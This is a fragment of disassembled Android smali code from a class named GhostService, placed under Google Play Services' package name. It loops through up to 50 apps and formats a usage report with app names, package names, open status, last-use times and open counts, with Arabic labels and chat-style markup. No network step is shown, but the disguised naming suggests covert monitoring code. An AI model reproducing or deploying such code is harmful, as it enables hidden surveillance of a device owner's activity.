    iget-boolean v1, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->isSystemApp:Z

    if-nez v1, :cond_0

    .line 7113
    iget-boolean v1, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->isOpened:Z

    if-eqz v1, :cond_4

    const-string v1, "\ud83d\udfe2"

    move-object v3, v1

    .line 7114
    :goto_2
    iget-boolean v1, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->isOpened:Z

    if-eqz v1, :cond_5

    const-string v1, "\u062a\u0645 \u0641\u062a\u062d\u0647\u0627"

    move-object v2, v1

    .line 7115
    :goto_3
    iget-wide v8, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->lastForegroundTime:J

    const-wide/16 v10, 0x0

    cmp-long v1, v8, v10

    if-lez v1, :cond_6

    new-instance v1, Ljava/util/Date;

    iget-wide v8, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->lastForegroundTime:J

    invoke-direct {v1, v8, v9}, Ljava/util/Date;-><init>(J)V

    invoke-virtual {v5, v1}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v1

    .line 7117
    :goto_4
    const-string v8, "\u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n"

    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 7118
    const-string v8, "\u2502  "

    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v8

    invoke-virtual {v8, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v8, " "

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    add-int/lit8 v8, v4, 0x1

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v8, ". *"

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    iget-object v8, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->appName:Ljava/lang/String;

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v8, "*\n"

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 7119
    const-string v3, "\u2502     \u2514\u2500 \ud83d\udce6 `"

    invoke-virtual {v6, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    iget-object v8, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->packageName:Ljava/lang/String;

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v8, "`\n"

    invoke-virtual {v3, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 7120
    const-string v3, "\u2502     \u2514\u2500 \ud83d\udd18 "

    invoke-virtual {v6, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v3, "\n"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 7121
    const-string v2, "\u2502     \u2514\u2500 \ud83d\udd50 \u0622\u062e\u0631 \u0627\u0633\u062a\u062e\u062f\u0627\u0645: "

    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 7122
    const-string v1, "\u2502     \u2514\u2500 \ud83d\udcca \u0639\u062f\u062f \u0645\u0631\u0627\u062a \u0627\u0644\u0641\u062a\u062d: "

    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    iget v2, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->openCount:I

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 7123
    const-string v1, "\u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518\n\n"

    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 7125
    iget-boolean v0, v0, Lcom/google/android/gms/services/GhostService$AppUsageData;->isOpened:Z

    if-eqz v0, :cond_3

    .line 7128
    :cond_3
    add-int/lit8 v0, v4, 0x1

    .line 7129
    const/16 v1, 0x32

    if-ge v0, v1, :cond_1

    move v4, v0

    goto/16 :goto_0

    .line 7113
    :cond_4
    const-string v1, "\ud83d\udd34"

    move-object v3, v1

    goto/16 :goto_2

    .line 7114
    :cond_5
    const-string v1, "\u0644\u0645 \u062a\u0641\u062a\u062d \u0628\u0639\u062f"

    move-object v2, v1

    goto/16 :goto_3

    .line 7115
    :cond_6
    const-string v1, "\u2014\u2014"
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto/16 :goto_4

    :catch_0
    move-exception v0

    goto/16 :goto_1
.end method
